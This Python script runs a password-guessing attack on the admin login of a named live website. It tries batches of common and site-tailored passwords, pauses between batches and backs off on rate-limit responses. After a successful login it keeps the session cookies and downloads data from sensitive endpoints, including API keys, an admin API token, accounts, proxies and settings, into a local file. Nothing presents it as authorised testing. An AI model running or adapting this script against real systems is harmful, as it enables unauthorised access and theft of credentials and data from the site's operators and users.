import json, urllib.request, urllib.error, http.cookiejar, ssl, time

BASE="https://anti.hotkey.top"
H={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
   "Origin":BASE,"Referer":BASE+"/","Accept":"application/json, text/plain, */*"}

def mk():
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ssl.create_default_context()))
    return cj,op

def call(op, method, path, body=None):
    h=dict(H); data=None
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    req=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        r=op.open(req, timeout=25); return r.status, r.read()[:100000].decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:2000].decode("utf-8","replace")
    except Exception as e:
        return -1, repr(e)

batches=[
 [("admin","Admin@1234"),("admin","admin@1234"),("admin","123456789"),("admin","12345678"),("admin","qwerty123")],
 [("admin","abc123456"),("admin","a123456"),("admin","Admin123456"),("admin","hotkey@123"),("ops","admin123")],
 [("admin","agy123456"),("admin","agy@123"),("admin","Hotkey@2026"),("admin","hotkey2026"),("admin","Muxla@123")],
 [("admin","123456a"),("admin","a123456789"),("admin","111111"),("admin","123123"),("admin","888888")],
 [("admin","666666"),("admin","Admin@2026"),("admin","hotkey@2026"),("admin","admin123456789"),("admin1","admin123")],
]
out={"logins":[], "hits":{}}
win=None
for bi,batch in enumerate(batches):
    for u,p in batch:
        cj,op=mk()
        st,b=call(op,"POST","/api/auth/login",{"username":u,"password":p})
        out["logins"].append({"u":u,"p":p,"st":st,"b":b[:160]})
        if st==429:
            break
        if st==200:
            win=(u,p,op,cj,b); break
    if win: break
    time.sleep(25)

if win:
    u,p,op,cj,b=win
    out["win"]={"u":u,"p":p,"body":b[:2000],"cookies":[c.name+"="+c.value for c in cj]}
    for path in ["/api/auth/me","/api/keys","/api/hub/endpoints","/api/vms","/api/portal/accounts",
                 "/api/admin/api-token","/api/settings","/api/overview","/api/templates","/api/usage/accounts",
                 "/api/portal/proxies","/api/admin/suppliers","/api/usage/summary","/api/admin/bridge/versions",
                 "/api/vms/sessions","/api/portal/stats","/api/dashboard/live"]:
        st,bb=call(op,"GET",path)
        out["hits"]["GET "+path]={"st":st,"b":bb[:40000]}
json.dump(out, open("anti0104_out.json","w"), ensure_ascii=False)
print("win", bool(win))
